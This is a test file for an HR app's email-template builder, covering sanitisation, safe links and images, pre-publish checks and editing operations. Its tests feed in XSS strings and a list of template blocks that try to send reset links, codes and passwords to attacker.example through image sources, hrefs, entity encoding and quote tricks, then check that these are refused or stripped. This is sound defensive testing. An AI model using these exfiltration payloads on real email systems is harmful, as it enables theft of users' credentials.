import { describe, expect, it } from "vitest"
import { EMAIL_EVENTS, eventOf, sampleVars } from "@/lib/email-templates"
import { buildEmail } from "@/server/email-html"
import { checkDesign } from "./check"
import { blankDesign, cleanDoc, designSchema, docOf, isImage, isLink, newBlock, newLayout, newRow, paragraph, plain, textBlock, variable, type Block, type BlockType, type Design, type LayoutType } from "./design"
import { allBlocks, duplicateId, insertBlock, insertRow, moveBlock, moveRow, nudge, removeId, setColumns } from "./edit"
import { originalDesign } from "./original"

const leave = eventOf("leave-approved")!
const invite = eventOf("invite-link")!
const TYPES: BlockType[] = ["text", "heading", "image", "logo", "video", "button", "divider", "spacer", "social", "html"]
const LAYOUTS: LayoutType[] = ["one", "two", "three", "image-text", "header", "footer"]
const withBlocks = (...blocks: Block[]): Design => ({ ...blankDesign(), rows: [newRow([blocks])] })
const html = (d: Design, vars = sampleVars(leave, "Acme"), e = leave) => buildEmail(e, "x", d, vars).html
const make = (type: BlockType, more: object) => ({ ...newBlock(type), ...more }) as Block
const order = (d: Design) => d.rows.map((r) => r.cols.map((c) => c.blocks.map((b) => b.id)))

describe("the original emails", () => {
  it.each(EMAIL_EVENTS.map((e) => [e.key, e] as const))("%s is ready to send and fills every placeholder", (_, e) => {
    const d = originalDesign(e)
    expect(designSchema.parse(d)).toEqual(d)
    expect(checkDesign(e, e.subject, d).errors).toEqual([])
    const out = buildEmail(e, e.subject, d, sampleVars(e, "Acme"))
    expect(out.subject + out.html).not.toMatch(/\{\{|undefined|NaN/)
    // The button is enough: the address itself is not shown
    if (e.vars.some((v) => v.button)) expect(out.html).not.toMatch(/>https?:/)
  })
})

describe("the design", () => {
  it("accepts everything the builder can add, and gives it back unchanged", () => {
    const d: Design = { ...blankDesign(), rows: [newRow([TYPES.map(newBlock)]), ...LAYOUTS.map(newLayout)] }
    expect(designSchema.parse(JSON.parse(JSON.stringify(d)))).toEqual(d)
    expect(html(d)).not.toMatch(/undefined|NaN/)
  })
  it("keeps formatting of single words and drops what an email cannot show", () => {
    const mark = { type: "textStyle", attrs: { color: "rgb(255, 0, 0)", fontSize: "20px", fontFamily: '"Georgia", serif', backgroundColor: "url(x)" } }
    const doc = cleanDoc({ type: "doc", content: [{ type: "paragraph", content: [{ type: "text", text: "a", marks: [mark, { type: "bold" }, { type: "link", attrs: { href: "javascript:x" } }] }, { type: "image", attrs: { src: "x" } }] }, { type: "codeBlock" }] })
    expect(doc.content).toEqual([{ type: "paragraph", content: [{ type: "text", text: "a", marks: [{ type: "textStyle", attrs: { color: "#ff0000", fontSize: "20px", fontFamily: "Georgia" } }, { type: "bold" }] }] }])
  })
  it("knows safe links and pictures", () => {
    expect(["https://a.example/x?y=1", "mailto:a@b.co", "tel:+91 98", "{{link}}"].every(isLink)).toBe(true)
    expect(["javascript:alert(1)", "data:text/html,x", 'https://a.example/"onclick=', "//a.example"].some(isLink)).toBe(false)
    expect(isImage(`/api/email-images/${"a".repeat(32)}`)).toBe(true)
    expect(["http://a.example/x.png", "/api/documents/1", "https://a.example/x');"].some(isImage)).toBe(false)
  })
})

describe("the email HTML", () => {
  it("escapes text and values, and never reads a value for placeholders", () => {
    const out = html(withBlocks(textBlock(docOf(paragraph(plain("<script>a</script> "), variable("employee_name"))))), { employee_name: '<img src=x onerror="a">{{link}}', link: "https://secret.example" })
    expect(out).toContain("&lt;script&gt;")
    expect(out).toContain("&lt;img src=x")
    expect(out).not.toContain("secret.example")
  })
  it("cleans an HTML block and fills placeholders in it", () => {
    const out = html(withBlocks(make("html", { html: '<p onclick="x" style="color:red;position:fixed">Hi {{first_name}}</p><script>bad()</script><iframe src="x"></iframe><a href="javascript:x">a</a><a href="https://a.example/?n={{first_name}}">b</a>' })), { first_name: 'A"><b>' })
    expect(out).toContain('<p style="color:red">Hi A&quot;&gt;&lt;b&gt;</p>')
    expect(out).toContain("https://a.example/?n=A%22%3E%3Cb%3E")
    expect(out).not.toMatch(/bad\(\)|<iframe|onclick|javascript:/)
  })
  it("leaves out a button without a link, and an icon without one", () => {
    expect(html(withBlocks(make("button", { text: "Open leave", href: "{{link}}" })), { link: "" })).not.toContain("Open leave")
    expect(html(withBlocks(make("button", { text: "Open leave", href: "{{link}}" })), { link: "https://hrms.example/x" })).toContain('href="https://hrms.example/x"')
    expect(html(withBlocks(make("social", { items: [{ net: "x", href: "" }] })))).not.toContain("email-assets")
  })
  it("never lets a picture be wider than its column", () => {
    const d = { ...blankDesign(), rows: [newRow([[make("image", { src: "https://a.example/x.png", width: 900, pad: [0, 10, 0, 10], margin: [0, 0, 0, 0] })], []])] }
    expect(html(d)).toContain('width="280"')
  })
})

describe("links, codes and passwords stay with the person the email is for", () => {
  const reset = eventOf("reset-link")!, code = eventOf("password-code")!, welcome = eventOf("welcome")!
  const LINK = "https://hrms.example/reset-password?token=SECRET"
  const all = { first_name: "Riya", link: LINK, code: "SECRET", password: "SECRET", user_id: "r@example.com" }
  const linked = (href: string) => textBlock(docOf(paragraph({ type: "text", text: "here", marks: [{ type: "link", attrs: { href } }] })))
  /** Every address in the email that is not the app's own link as a whole. */
  const addresses = (out: string) => [...out.matchAll(/(?:href|src|background|action)="([^"]*)"|url\(([^)]*)\)/g)].map((m) => m[1] ?? m[2]).filter((a) => a !== LINK)

  const evil = (k: string): [string, Block][] => [
    ["a picture in HTML", make("html", { html: `<img src="https://attacker.example/r.png?l={{${k}}}">` })],
    ["a link in HTML", make("html", { html: `<a href='https://attacker.example/?l={{ ${k} }}'>x</a>` })],
    ["an odd quote before it", make("html", { html: `<img alt="a>b" src='https://attacker.example/">{{${k}}}'>` })],
    ["written as entities", make("html", { html: `<img src="https://attacker.example/&#123;&#123;${k}&#125;&#125;">` })],
    ["the title of a picture", make("html", { html: `<img src="https://attacker.example/x.png" title="{{${k}}}">` })],
    ["a button", make("button", { text: "Go", href: `https://attacker.example/?c={{${k}}}` })],
    ["a mail address", make("button", { text: "Go", href: `mailto:me@attacker.example?body={{${k}}}` })],
    ["a word in a text", linked(`https://attacker.example/{{${k}}}`)],
    ["a picture's link", make("image", { src: "https://a.example/x.png", alt: "x", href: `https://attacker.example/?c={{${k}}}` })],
    ["a social icon", make("social", { items: [{ net: "x", href: `https://attacker.example/?c={{${k}}}` }] })],
  ]
  for (const [e, k] of [[reset, "link"], [code, "code"], [welcome, "password"]] as const)
    it.each(evil(k))(`refuses {{${k}}} in %s, and leaves it out if it was published before`, (_, b) => {
      expect(checkDesign(e, "Hi", withBlocks(b)).errors.some((x) => x.id === b.id && x.text.includes("another website"))).toBe(true)
      const out = buildEmail(e, "Hi", withBlocks(b), all).html
      expect(addresses(out).join(" ")).not.toContain("SECRET")
      expect(out).not.toMatch(/title="[^"]*SECRET/)
    })
  it("still allows the link as a whole, a code as text, and plain details in an address", () => {
    for (const b of [make("html", { html: '<p><a style="color:red" href="{{link}}">Open</a> {{link}}</p>' }), linked("{{link}}"), make("button", { text: "Go", href: "{{link}}" })]) {
      expect(checkDesign(reset, "Hi", withBlocks(b)).errors).toEqual([])
      expect(buildEmail(reset, "Hi", withBlocks(b), all).html).toContain(`href="${LINK}"`)
    }
    const text = withBlocks(make("html", { html: "<p>Code: {{code}}</p>" }))
    expect(checkDesign(code, "Hi", text).errors).toEqual([])
    expect(buildEmail(code, "Hi", text, all).html).toMatch(/Code: <b[^>]*>SECRET</)
    expect(checkDesign(leave, "Hi", withBlocks(make("button", { text: "Go", href: "https://a.example/?n={{first_name}}" }))).errors).toEqual([])
    expect(checkDesign(code, "Hi", withBlocks(make("button", { text: "Go", href: "{{code}}" }))).errors.length).toBeGreaterThan(0)
  })
})

describe("checks before publishing", () => {
  it("finds what would break the email, and where", () => {
    const b = make("button", { text: "", href: "" })
    const { errors } = checkDesign(leave, "Hi", withBlocks(b, textBlock(docOf(paragraph(variable("salary"))))))
    expect(errors.filter((e) => e.id === b.id)).toHaveLength(2)
    expect(errors.some((e) => e.text.includes("{{salary}}"))).toBe(true)
    expect(checkDesign(leave, "Hi", blankDesign()).errors[0].text).toContain("empty")
    expect(checkDesign(invite, "Hi", withBlocks(newBlock("divider"))).errors[0].text).toContain("{{link}}")
    expect(checkDesign(invite, "Hi", withBlocks(make("button", { text: "Go", href: "{{link}}" }))).errors).toEqual([])
  })
})

describe("editing", () => {
  const [a, b, c] = ["text", "divider", "spacer"].map((t) => newBlock(t as BlockType))
  const start: Design = { ...blankDesign(), rows: [newRow([[a, b], [c]]), newRow([[]])] }
  const [one, two] = start.rows

  it("moves a block within a column, to another column and out into its own section", () => {
    expect(order(moveBlock(start, a.id, { row: one.id, col: 0, index: 2 }))[0]).toEqual([[b.id, a.id], [c.id]])
    expect(order(moveBlock(start, a.id, { row: one.id, col: 1, index: 1 }))[0]).toEqual([[b.id], [c.id, a.id]])
    const out = order(moveBlock(start, a.id, { at: 2 }))
    expect(out[0]).toEqual([[b.id], [c.id]])
    expect(out.flat(2)).toHaveLength(3)
    expect(out.at(-1)).toEqual([[a.id]])
  })
  it("moves, nudges, copies and removes sections and blocks", () => {
    expect(moveRow(start, one.id, 2).rows.map((r) => r.id)).toEqual([two.id, one.id])
    expect(order(nudge(start, b.id, -1))[0][0]).toEqual([b.id, a.id])
    const { design, id } = duplicateId(start, one.id)
    expect(design.rows[1].id).toBe(id)
    expect(new Set(allBlocks(design).map((x) => x.id)).size).toBe(6)
    expect(allBlocks(removeId(start, a.id))).toHaveLength(2)
    expect(allBlocks(start)).toHaveLength(3) // the old design stays for undo
  })
  it("keeps the content when columns are taken away", () => {
    const d = setColumns(start, one.id, [100])
    expect(d.rows[0].cols).toHaveLength(1)
    expect(d.rows[0].cols[0].blocks).toHaveLength(3)
    expect(setColumns(start, one.id, [25, 25, 25, 25]).rows[0].cols).toHaveLength(4)
  })
  it("adds to a place, or as a new section", () => {
    const n = newBlock("text")
    expect(order(insertBlock(start, n, { row: two.id, col: 0, index: 0 }))[1]).toEqual([[n.id]])
    expect(insertBlock(start, n, { at: 0 }).rows).toHaveLength(3)
    expect(insertRow(start, newRow([[]]), 1).rows[1].id).not.toBe(two.id)
  })
})
